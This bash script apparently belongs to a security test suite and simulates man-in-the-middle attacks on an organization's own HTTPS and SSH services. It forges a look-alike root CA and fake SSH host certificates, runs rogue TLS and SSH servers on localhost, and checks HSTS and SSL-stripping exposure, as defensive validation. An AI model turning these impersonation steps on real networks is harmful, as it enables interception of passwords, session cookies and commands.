#!/bin/bash
# Attack 1 - Man-in-the-middle on HTTPS (web) and on SSH (administration).
#
# Logic: an attacker on the client's path (same Wi-Fi with ARP spoofing, a
# rogue access point, a poisoned DNS answer for www.cc.local / ssh.cc.local)
# redirects the victim to a server of their own and impersonates the real one,
# to read passwords, TOTP codes and session cookies (web) or commands (SSH).
# The redirection itself is not the interesting part (it cannot be prevented
# on networks the organization does not control); what decides the attack is
# whether the victim's client accepts the impersonating server. So the redirect
# is simulated (curl --connect-to, ssh to a local port) and the rogue servers
# run on this machine:
#   - TLS:  openssl s_server with (a) a self-signed certificate for www.cc.local
#           and (b) a certificate from a fake CA with the same name as the CC
#           Root CA ("look-alike" CA).
#   - SSH:  an unprivileged sshd with (a) a plain host key and (b) a host
#           certificate for ssh.cc.local signed by a fake host CA.
# It also checks the real site for what makes SSL stripping possible (plain HTTP
# content, missing HSTS).
#
#   TARGET=<fw WAN> CA=cc-root-ca.pem HOST_CA=ssh_host_ca.pub infra/attacks/10-mitm.sh
#
# CA: the real CC Root CA (what a correctly configured client trusts);
# HOST_CA: the real SSH host CA public key (the @cert-authority line of the clients).
. "$(dirname "$0")/lib.sh"
CA=${CA:?set CA to the CC Root CA certificate (PEM)}
HOST_CA=${HOST_CA:?set HOST_CA to the SSH host CA public key}
banner "Attack 1 - man-in-the-middle (rogue HTTPS and SSH servers)"
W=$WORK

title "1a. HTTPS"
step "Attacker: forge the server certificates"
subj=$(openssl x509 -in "$CA" -noout -subject -nameopt RFC2253 | sed 's/^subject=//')
echo "real CA subject: $subj   (copied into the fake CA)"
openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-384 -nodes -days 30 -keyout $W/fca.key -out $W/fca.pem \
  -subj "/$(tr ',' '/' <<<"$subj" | awk -F/ '{for(i=NF;i>0;i--) printf "%s%s",$i,(i>1?"/":"")}')" \
  -addext basicConstraints=critical,CA:TRUE -addext keyUsage=critical,keyCertSign,cRLSign 2>/dev/null
openssl req -newkey ec -pkeyopt ec_paramgen_curve:P-384 -nodes -keyout $W/leaf.key -out $W/leaf.csr -subj "/CN=$WWW" 2>/dev/null
printf 'subjectAltName=DNS:%s\nextendedKeyUsage=serverAuth\n' "$WWW" > $W/ext
openssl x509 -req -in $W/leaf.csr -CA $W/fca.pem -CAkey $W/fca.key -CAcreateserial -days 30 -extfile $W/ext -out $W/leaf.pem 2>/dev/null
openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-384 -nodes -days 30 -keyout $W/self.key -out $W/self.pem \
  -subj "/CN=$WWW" -addext "subjectAltName=DNS:$WWW" 2>/dev/null
echo "fake CA:    $(openssl x509 -in $W/fca.pem -noout -subject -fingerprint -sha256 | tr '\n' ' ')"
echo "real CA:    $(openssl x509 -in "$CA" -noout -subject -fingerprint -sha256 | tr '\n' ' ')"
cat $W/leaf.pem $W/fca.pem > $W/chain.pem
openssl s_server -quiet -accept 127.0.0.1:18443 -cert $W/chain.pem -key $W/leaf.key -www >$W/s1.log 2>&1 &
openssl s_server -quiet -accept 127.0.0.1:18444 -cert $W/self.pem -key $W/self.key -www >$W/s2.log 2>&1 &
sleep 1

victim() {  # victim LABEL PORT CURL-OPTIONS...
  local label=$1 port=$2; shift 2
  local out rc
  out=$(curl -s --max-time 5 --connect-to "$WWW:443:127.0.0.1:$port" "$@" "https://$WWW/login" -o $W/body 2>&1); rc=$?
  if [ $rc = 0 ]; then success "$label: the client accepted the rogue server (the attacker reads the request)"
  else blocked "$label: curl exit $rc ($(curl -s --connect-to "$WWW:443:127.0.0.1:$port" "$@" "https://$WWW/" -o /dev/null -w '%{errormsg}' 2>/dev/null; echo -n "$out" | head -c 120))"; fi
}
step "Victim with the CC Root CA (the organization's clients)"
victim "fake CA with the same name as the CC Root CA" 18443 --cacert "$CA"
victim "self-signed certificate for $WWW" 18444 --cacert "$CA"
step "Victim with only the public trust store (a browser that never installed the CC Root CA)"
victim "fake CA, system trust store" 18443
step "Careless victim that ignores certificate errors (curl -k / clicking 'Proceed anyway')"
victim "fake CA, verification disabled" 18443 -k

step "SSL stripping: does the real site ever serve content over plain HTTP?"
r=$(curl -s --max-time 8 -o $W/http.html -w '%{http_code} %{redirect_url}' -H "Host: $WWW" "http://$TARGET:$HTTP_PORT/login")
echo "http://$WWW/login -> $r"
if [[ $r == 000* ]]; then note "the real site does not answer (banned?): SSL stripping checks skipped"; else
[[ $r == 301\ https://* ]] && ! grep -q 'name="password"' $W/http.html \
  && blocked "HTTP only redirects to HTTPS (no form, no cookie over HTTP)" || success "content served over HTTP: $r"
hsts=$(web -D - -o /dev/null "https://$WWW/login" | tr -d '\r' | grep -i '^strict-transport-security')
echo "$hsts"
[[ $hsts == *max-age=31536000* ]] && blocked "HSTS (1 year): after the first visit the browser never tries HTTP, nor lets the user bypass a certificate error" \
  || success "no HSTS: sslstrip works on every visit"
[[ $hsts == *preload* ]] || note "no 'preload': the very first visit of a new browser can still be stripped (residual risk)"
fi

title "1b. SSH"
cat > $W/known_hosts <<EOF
@cert-authority ssh.cc.local $(cat "$HOST_CA")
EOF
step "Real server: host certificate"
ssh-keyscan -c -p "$SSH_PORT" "$TARGET" 2>/dev/null | awk '{print $2, $3}' > $W/realcert.pub
if [ -s $W/realcert.pub ]; then
  ssh-keygen -L -f $W/realcert.pub | grep -E 'Type|Signing CA|Principals|ssh.cc|Valid' | sed 's/^ */        /'
  echo "        pinned host CA: $(ssh-keygen -lf "$HOST_CA")"
else note "could not read the real host certificate (banned?)"; fi

step "Attacker: rogue sshd on 127.0.0.1:12222"
ssh-keygen -q -t ed25519 -N '' -f $W/hk -C rogue
ssh-keygen -q -t ed25519 -N '' -f $W/fakehostca -C fake-host-ca
cp $W/hk $W/hk2; cp $W/hk.pub $W/hk2.pub
ssh-keygen -q -s $W/fakehostca -h -I www-rogue -n ssh.cc.local,"$TARGET" -V -5m:+1d $W/hk2.pub
rogue() {  # rogue HOSTKEY [HOSTCERT]
  [ -f $W/rogue.pid ] && kill "$(cat $W/rogue.pid)" 2>/dev/null; sleep 0.5
  { echo "Port 12222"; echo "ListenAddress 127.0.0.1"; echo "HostKey $1"; [ -n "${2:-}" ] && echo "HostCertificate $2"
    echo "PidFile $W/rogue.pid"; echo "UsePAM no"; echo "StrictModes no"; echo "LogLevel VERBOSE"; } > $W/rogue.cfg
  /usr/sbin/sshd -f $W/rogue.cfg -E $W/rogue.log; sleep 1
}
ssh-keygen -q -t ed25519 -N '' -f $W/victimkey -C victim
sshv() {  # sshv KNOWN_HOSTS STRICT
  ssh -p 12222 -o HostKeyAlias=ssh.cc.local -o UserKnownHostsFile="$1" -o StrictHostKeyChecking="$2" -o BatchMode=yes \
      -o ConnectTimeout=5 -o IdentitiesOnly=yes -i $W/victimkey admin@127.0.0.1 true 2>&1 | tail -2 | tr '\n' ' '
}
check_ssh() {  # check_ssh LABEL OUTPUT
  if [[ $2 == *"Permission denied"* ]]; then success "$1: host key accepted, the session was set up with the rogue server ($2)"
  else blocked "$1: $2"; fi
}
rogue $W/hk
echo "rogue host key: $(ssh-keygen -lf $W/hk.pub)"
check_ssh "victim with the pinned host CA vs rogue plain host key" "$(sshv $W/known_hosts yes)"
rogue $W/hk2 $W/hk2-cert.pub
echo "rogue host certificate signed by: $(ssh-keygen -lf $W/fakehostca.pub)"
check_ssh "victim with the pinned host CA vs rogue certificate from a fake host CA" "$(sshv $W/known_hosts yes)"
step "Contrast: a client that trusts on first use (empty known_hosts, accept-new)"
: > $W/tofu; check_ssh "TOFU victim, first connection" "$(sshv $W/tofu accept-new)"
grep -E 'publickey|Accepted|Failed' $W/rogue.log | tail -2 | sed 's/^/        rogue log: /'
note "even when the victim accepts the rogue server, public-key authentication cannot be relayed to the real sshd: the signature covers the session ID of the rogue connection"
